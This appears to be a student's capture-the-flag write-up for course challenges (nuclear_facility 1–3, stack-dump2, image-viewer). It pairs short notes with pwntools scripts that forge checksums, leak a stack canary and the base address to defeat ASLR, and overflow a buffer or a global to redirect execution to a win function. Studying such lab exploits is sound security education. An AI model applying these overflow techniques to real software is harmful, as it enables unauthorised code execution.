# nuclear_facility 1

## General overview of problems faced

- figuring out how the checksum works, where two bytes would need to sum to the remaining buffer after these two bytes.

## Script/Command used

```python
from pwn import *

host = "6447.lol"
port = "5002"
local = "./nuclear_facility"
from pwn import *

p = remote(host, port)
# p = process(local)

p.sendline(b'U')
key = b'FW12'
result = b'\x00\x00'
print(list(result))
payload = key + result * 508
p.sendline(payload)

p.interactive()
```

# stack-dump2

## General overview of problems faced

- Extract the leak canary address to get the canary value from executing option 'd' after I inserted the canary address via option 'i'
- Same as stack-dump, however, there's ASLR enabled so I can't simply use the default win_addr.
- Need to find the base address, which I got from doing option 'p', and extracting the first line.
- calculate the win address from win's offset + the base address

## Script/Command used

```python
from pwn import *

host = "6447.lol"
port = "5003"
local = "./stack-dump2"
from pwn import *

p = remote(host, port)
# p = process(local)

# Getting the canary's address
p.recvuntil(b"pointer ")
ext = p.recvline().strip()
log.info(f"{ext}")
# shift the pointer to point to the canary position
canary_addr = p64(int(ext, 16) + 65)

# Send the canary addr
p.sendline(b'i')
p.sendline(canary_addr + b'\n')

# Get the canary value from memory dump that we leaked by providing the canary address
p.sendline(b'd')
p.recvuntil(b'at ')
ext2 = p.recvline().strip()
# log.info(f"{ext2}")
canary = ext2.split(b": ")[1][0:8]
log.info(f"{canary}")

# Get the base addr and calculate the win address
p.sendline(b'p')
p.recvuntil(b"uit\n")
ext3 = p.recvline().strip()
base_addr = ext3.split(b" ")[1].split(b"-")[0]
win_offset = 0x1219
win_addr = int(base_addr, 16) + win_offset

# Insert bof payload
p.sendline(b'i')
overflow_till_canary = b'A' * 56
overflow_after_canary = b'a' * 16
rbp = b'A' * 8
rip = p64(win_addr)
p.sendline(overflow_till_canary + canary + overflow_after_canary + rbp + rip + b'\n')

# exit the loop() to go into win() as we changed the RIP of loop()
p.sendline(b'q')

p.interactive()
```

# nuclear_facility 2

## General overview of problems faced

- understand how the checksum() function works
- understanding how to turn the sum of the switch case instruction into 2 bytes and ensure it is mod by 256 as the program will typecast it to uint8_t.
- I know there's a print_flag_2() function in run() function, but to get to there it expects the reactor to be > 28000, so i need something that that increment the reactor whilst ensure flag 1 and flag 2 remains true.
- understanding how the overall program structure works, like simple saying doing \x33 then \x35 wouldn't execute two switch case statements because when doing \x33 (case 3), it will increment the counter and read \x35 to check if it is not equal to 0x30.
- my exploit state transitions during firmware execution are as follows: 3 (change the flag2 to true) -> 8 (change the flag1 to true) -> 6 \* 29 (adds 1000 to rpm_speed) -> 5 (run the firmware)

## Script/Command used

```python
from pwn import *

host = "6447.lol"
port = "5002"
local = "./nuclear_facility"
from pwn import *

p = remote(host, port)
# p = process(local)

p.sendline(b'U')
key = b'FW12'
expect = b'\x33\x00'
expect += b'\x38\x00'
expect += b'\x36' * 29
expect += b'\x35\x00'
print(sum(expect))

total_count = b'\x33'
total_count += b'\x38'
total_count += b'\x36' * 29
total_count += b'\x35'
print(list(total_count))
sum_value = sum(total_count) % 256

print(sum_value)
print(sum_value.to_bytes(2, 'little'))
result = sum_value.to_bytes(2, 'little').ljust(2, b'\x00')


print(list(result))
input_len = len(key) + len(result) + len(expect)
payload = key + result + expect + b'\x00' * (0x200 - input_len)
p.send(payload)
# pause()
p.sendline(b'E')
p.interactive()
```

# image-viewer

## General overview of problems faced

- I noticed that it extracts an image via `images[atoi(buf)]`, but this is vulnerable because if enter anything that is numeric ascii, then it would succesfully extract it, rather than seg faulting.
- I believe I need to somehow inject an image struct in the buffer where it has these fields, e.g Image {5, flag.txt}, so I can i read whatever is in flag.txt.

## Script/Command used

```python
print "no-code-sad-sad-6-7"
```

# nuclear_facility 3

## General overview of problems faced

- Similar explanation in nuclear_facility 2.
- I know that run() function is being executed dynamically from a global variable, and my goal is set it to be win addr or simply change the last few bytes of run's function address to win's offset.
- moreover, I need to ensure flag 1 and flag 2 remains true.
- I noticed that global variable before the global variable that contains the run function is being modified and has no restriction. This means I can overflow into the place that stores run's function. I checked that the difference to reach to where run function is stored is 32 bytes away. After the 32 bytes, I can add win's offset in little endian form.
- my exploit state transitions during firmware execution are as follows: 3 (change the flag2 to true) -> 8 (change the flag1 to true) -> 2 \* 32 (to skip this area to reach where run function is stored) -> 2 (add \x59 - last byte of win's offset) -> 2 (add \x74 - second byte of win's offset) -> 5 (run the firmware)

## Script/Command used

```python
from pwn import *

host = "6447.lol"
port = "5002"
local = "./nuclear_facility"
from pwn import *

p = remote(host, port)
# p = process(local)

p.sendline(b'U')
key = b'FW12'
expect = b'\x33\x00'
expect += b'\x38\x00'
expect += b'\x32\x00' * 32
expect += b'\x32\x59'
expect += b'\x32\x74'
expect += b'\x35\x00'
print(sum(expect))

total_count = b'\x33'
total_count += b'\x38'
total_count += b'\x32\x00' * 32
total_count += b'\x32\x59'
total_count += b'\x32\x74'
total_count += b'\x35'
print(list(total_count))
sum_value = sum(total_count) % 256

print(sum_value)
# print(sum_value.to_bytes(2, 'little'))
result = sum_value.to_bytes(2, 'little').ljust(2, b'\x00')


print(list(result))
input_len = len(key) + len(result) + len(expect)
payload = key + result + expect + b'\x00' * (0x200 - input_len)
# pause()
p.send(payload)
# pause()
p.sendline(b'E')
p.interactive()
```
